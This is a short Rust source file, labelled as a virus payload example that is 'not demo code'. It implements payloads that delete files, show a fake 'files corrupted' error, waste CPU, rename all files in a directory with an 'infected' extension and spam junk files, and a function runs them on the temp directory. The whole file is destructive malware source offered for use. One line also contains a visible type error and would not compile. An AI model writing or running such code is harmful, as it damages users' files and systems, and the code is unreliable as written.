// Simple Virus Payload Example - Not Demo Code
// Basic example of virus payloads

use std::fs;
use std::path::Path;
use std::process::Command;

pub struct SimplePayload;

impl SimplePayload {
    pub fn new() -> Self {
        Self
    }

    // Simple: Delete a file
    pub fn delete_file(&self, path: &Path) -> bool {
        fs::remove_file(path).is_ok()
    }

    // Simple: Create fake error message
    pub fn show_fake_error(&self) {
        #[cfg(windows)]
        {
            Command::new("msg")
                .args(&["*", "System Error: Files corrupted"])
                .output()
                .ok();
        }
    }

    // Simple: Consume CPU for a short time
    pub fn consume_cpu(&self, duration_secs: u64) {
        let start = std::time::Instant::now();

        while start.elapsed().as_secs() < duration_secs {
            // Busy loop to consume CPU
            let mut x = 0;
            for _ in 0..100000 {
                x += 1;
            }
        }
    }

    // Simple: Rename files with virus extension
    pub fn rename_files(&self, directory: &Path, extension: &str) {
        if let Ok(entries) = fs::read_dir(directory) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_file() {
                    if let Some(file_name) = path.file_name() {
                        let new_name = format!("{}.{}", file_name.to_string_lossy(), extension);
                        let new_path = path.with_file_name(new_name);

                        let _ = fs::rename(&path, &new_path);
                    }
                }
            }
        }
    }

    // Simple: Create junk files
    pub fn create_junk_files(&self, directory: &Path, count: usize) {
        for i in 0..count {
            let file_name = format!("temp_file_{}.tmp", i);
            let file_path = directory.join(file_name);

            let junk_data = vec![0u8; 1024]; // 1KB of zeros
            let _ = fs::write(file_path, junk_data);
        }
    }
}

// Simple usage example
pub fn simple_payload_example() {
    let payload = SimplePayload::new();

    // Example payloads
    payload.show_fake_error();

    payload.consume_cpu(2); // Consume CPU for 2 seconds

    if let Ok(temp_dir) = std::env::temp_dir() {
        payload.create_junk_files(&temp_dir, 5);
        payload.rename_files(&temp_dir, "infected");
    }

    println!("Payloads executed");
}